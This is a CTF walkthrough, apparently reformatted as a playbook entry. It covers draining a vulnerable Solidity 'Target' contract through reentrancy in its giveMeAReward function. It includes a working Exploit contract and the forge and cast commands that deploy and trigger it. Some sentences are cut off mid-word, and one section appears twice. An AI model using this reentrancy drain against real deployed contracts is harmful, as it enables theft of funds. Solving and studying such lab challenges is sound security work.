# Blockchain (by @g4B and @mc giangi)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28E1FDE80897C066`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/misc/medium/blockchain/walkthrough.md
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/medium/blockchain/walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

The challenge provides two instances. A RPC endpoint to a local geth node with the Setup and Target contracts deployed, and a netcat connection to interact with the challenge script. The goal is to drain the Target contract. Success is measured by the Setup contract's isSolved() function, which will return true once the Target's balance is zero.

## Concept

Let's examine the Target.sol contract. At first glance, we see the developer is aware of reentrancy attacks. The withdraw function is correctly secured with a noReentrant modifier, which follows the Checks-Effects-Interactions pattern (by using a mutex). However, the giveMeAReward function, which also transfers Ether, does not use this modifier. More importantly, it violates the Checks-Effects-Interactions pattern: Check: It calls notSoFast(), which checks the lastAction timestamp. Interaction: It performs the external call: user.<REDACTED_FLAG>(""). Effect: Only after the external call, it updates the state: lastAction[msg.sender] = block.timestamp;. Because the state update happens aft

## Objective

Reproduce the documented solution for Blockchain (by @g4B and @mc giangi) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. Exploitation Strategy
- 4. Execution
- 4. Execution (command 2)

## Tools

netcat

## Phases

### exploitation: 3. Exploitation Strategy

Our attack plan is as follows: 1. Create an Exploit contract that will recursively call giveMeAReward. 2. The Exploit contract's receive() function will be the attack vector. 3. The loop will be: Exploit calls attack(). attack() calls Target.giveMeAReward(). Target sends 1 ETH to Exploit, triggering Exploit.receive(). Exploit.receive() calls Target.giveMeAReward() again. This loop repeats until the Target's balance is less than 1 ETH. 4. The Target starts with 100 ETH, so this loop will run 100

Documented artifact:
// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

interface TargetVault {
    function giveMeAReward(address users) external;
}

contract Exploit {
    TargetVault public target;
    address public justmyself;

    constructor(address _vault) payable {
        target = TargetVault(_vault);
        justmyself = payable(address(this));
    }

    function attack() public payable {
        target.giveMeAReward(justmyself);
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.giveMeAReward(justmyself);
        }
    }
}

### analysis: 4. Execution

First, we deploy the Exploit contract, passing the Target's address to its constructor. This will give us the deployed address, which we'll call $ATTACKER_CONTRACT. Next, we launch the attack. A simple cast send will fail due to gas estimation errors or client-side fee caps. The 100-deep recursive call is too complex to estimate, and the potential fee (Gas Limit \* Gas Price) will exceed cast's default safety cap. To succeed, we must manually override the gas limit parameter: gas-limit 700000000

```bash
forge create Attacker.sol:Exploit \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY \
    --broadcast \
    --constructor-args $TARGET
```

### analysis: 4. Execution (command 2)

First, we deploy the Exploit contract, passing the Target's address to its constructor. This will give us the deployed address, which we'll call $ATTACKER_CONTRACT. Next, we launch the attack. A simple cast send will fail due to gas estimation errors or client-side fee caps. The 100-deep recursive call is too complex to estimate, and the potential fee (Gas Limit \* Gas Price) will exceed cast's default safety cap. To succeed, we must manually override the gas limit parameter: gas-limit 700000000

```bash
cast send $ATTACKER_CONTRACT "attack()" \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY \
    --gas-limit 700000000
```

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/misc/medium/blockchain/walkthrough.md`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/misc/medium/blockchain/walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
